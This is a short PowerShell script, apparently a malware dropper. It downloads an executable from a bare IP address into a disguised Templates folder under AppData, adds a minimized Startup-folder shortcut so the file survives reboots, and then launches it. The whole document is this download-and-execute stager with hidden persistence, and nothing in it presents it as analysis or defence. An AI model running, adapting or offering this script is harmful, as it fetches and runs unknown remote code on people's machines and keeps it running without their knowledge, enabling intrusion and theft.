$u = 'https://45.9.1.41/agent.exe'
$dst = Join-Path $env:APPDATA 'Microsoft\Windows\Templates\agent.exe'
(New-Object Net.WebClient).DownloadFile($u, $dst)
$lnk = (New-Object -ComObject WScript.Shell).CreateShortcut("$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\agent.lnk")
$lnk.TargetPath = $dst
$lnk.WindowStyle = 7
$lnk.Save()
Start-Process $dst
